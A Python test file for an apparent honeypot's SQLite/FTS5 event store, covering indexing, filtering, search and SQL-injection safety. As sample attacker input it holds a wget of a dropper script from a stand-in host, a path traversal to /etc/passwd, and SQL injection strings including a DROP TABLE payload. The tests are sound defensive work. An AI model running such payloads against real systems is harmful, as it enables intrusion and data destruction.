"""Tests for SQLite + FTS5 storage, indexing, filtering, search, and SQLi safety."""

from __future__ import annotations

import sqlite3
from datetime import datetime, timedelta, timezone
from pathlib import Path

from collector.schema import SentinelEvent, ServiceName
from storage.sqlite_store import SQLiteEventStore


def _make_event(
    *,
    event_id: str,
    minutes_offset: int = 0,
    source_ip: str = "127.0.0.1",
    service: ServiceName = ServiceName.SSH,
    event_type: str = "ssh_command_input",
    session_id: str = "sess-1",
    raw_input: str = "whoami",
) -> SentinelEvent:
    base = datetime(2026, 12, 21, 10, 0, 0, tzinfo=timezone.utc)
    return SentinelEvent(
        event_id=event_id,
        timestamp=base + timedelta(minutes=minutes_offset),
        source_ip=source_ip,
        service=service,
        event_type=event_type,
        session_id=session_id,
        raw_input=raw_input,
        metadata={"note": "test"},
    )


def test_sqlite_indexes_and_fts5_table_created(tmp_path: Path) -> None:
    """Storage initializes FTS5 virtual table and indexes on time, IP, service, and type."""
    db_path = tmp_path / "sentinel.db"
    SQLiteEventStore(db_path)

    conn = sqlite3.connect(db_path)
    try:
        names = {
            row[0]
            for row in conn.execute(
                "SELECT name FROM sqlite_master WHERE type IN ('table', 'index');"
            ).fetchall()
        }
    finally:
        conn.close()

    assert "events" in names
    assert "events_fts" in names
    assert "idx_events_timestamp" in names
    assert "idx_events_source_ip" in names
    assert "idx_events_service" in names
    assert "idx_events_event_type" in names


def test_insert_deduplicates_list_and_filter_events(tmp_path: Path) -> None:
    """Duplicate event_ids are ignored cleanly; list and filters return expected records."""
    store = SQLiteEventStore(tmp_path / "sentinel.db")
    e1 = _make_event(
        event_id="evt-1",
        minutes_offset=1,
        source_ip="127.0.0.1",
        service=ServiceName.SSH,
        event_type="ssh_command_input",
        raw_input="uname -a",
    )
    e2 = _make_event(
        event_id="evt-2",
        minutes_offset=5,
        source_ip="10.0.0.2",
        service=ServiceName.HTTP_LOGIN,
        event_type="http_login_attempt",
        raw_input="POST /login",
    )
    e3 = _make_event(
        event_id="evt-3",
        minutes_offset=10,
        source_ip="10.0.0.2",
        service=ServiceName.API,
        event_type="api_users_request",
        raw_input="GET /api/v1/users?id=1' OR '1'='1",
    )

    inserted, dupes = store.insert_events([e1, e2, e3, e1])
    assert inserted == 3
    assert dupes == 1
    assert store.count_events() == 3

    listed = store.list_events(limit=10)
    assert [e.event_id for e in listed] == ["evt-3", "evt-2", "evt-1"]

    by_ip = store.filter_events(source_ip="10.0.0.2")
    assert [e.event_id for e in by_ip] == ["evt-3", "evt-2"]

    by_service = store.filter_events(service=ServiceName.SSH)
    assert [e.event_id for e in by_service] == ["evt-1"]

    by_type = store.filter_events(event_type="http_login_attempt")
    assert [e.event_id for e in by_type] == ["evt-2"]

    t_start = datetime(2026, 12, 21, 10, 3, 0, tzinfo=timezone.utc)
    t_end = datetime(2026, 12, 21, 10, 7, 0, tzinfo=timezone.utc)
    by_time = store.filter_events(start_time=t_start, end_time=t_end)
    assert [e.event_id for e in by_time] == ["evt-2"]


def test_search_events_fts5_and_sql_injection_safety(tmp_path: Path) -> None:
    """FTS5 search finds records accurately and safely neutralizes SQLi & syntax payloads."""
    store = SQLiteEventStore(tmp_path / "sentinel.db")
    e1 = _make_event(
        event_id="evt-ssh",
        service=ServiceName.SSH,
        raw_input="wget http://evil.invalid/dropper.sh",
    )
    e2 = _make_event(
        event_id="evt-api",
        minutes_offset=2,
        service=ServiceName.API,
        event_type="api_users_request",
        raw_input="GET /api/v1/users?file=../../etc/passwd",
    )
    e3 = _make_event(
        event_id="evt-sqli",
        minutes_offset=3,
        service=ServiceName.API,
        event_type="api_users_request",
        raw_input="GET /api/v1/users?id=1' OR '1'='1",
    )
    store.insert_events([e1, e2, e3])

    hits = store.search_events("dropper")
    assert [e.event_id for e in hits] == ["evt-ssh"]

    filtered_hits = store.search_events("passwd", service=ServiceName.API)
    assert [e.event_id for e in filtered_hits] == ["evt-api"]

    # Punctuation-only fallback search finds literal traversal sequence safely.
    trav_hits = store.search_events("../../")
    assert [e.event_id for e in trav_hits] == ["evt-api"]

    # SQL injection & FTS5 operator payloads must never crash or corrupt the DB.
    adversarial_queries = [
        "'; DROP TABLE events; --",
        "1' OR '1'='1",
        '" OR 1=1 --',
        "AND OR NOT () * ^ :",
        "unclosed \"quote",
        "***---///",
        "%",
        "_",
    ]
    for q in adversarial_queries:
        results = store.search_events(q)
        assert isinstance(results, list)

    # Confirm all 3 rows remain intact after SQLi attempts.
    assert store.count_events() == 3
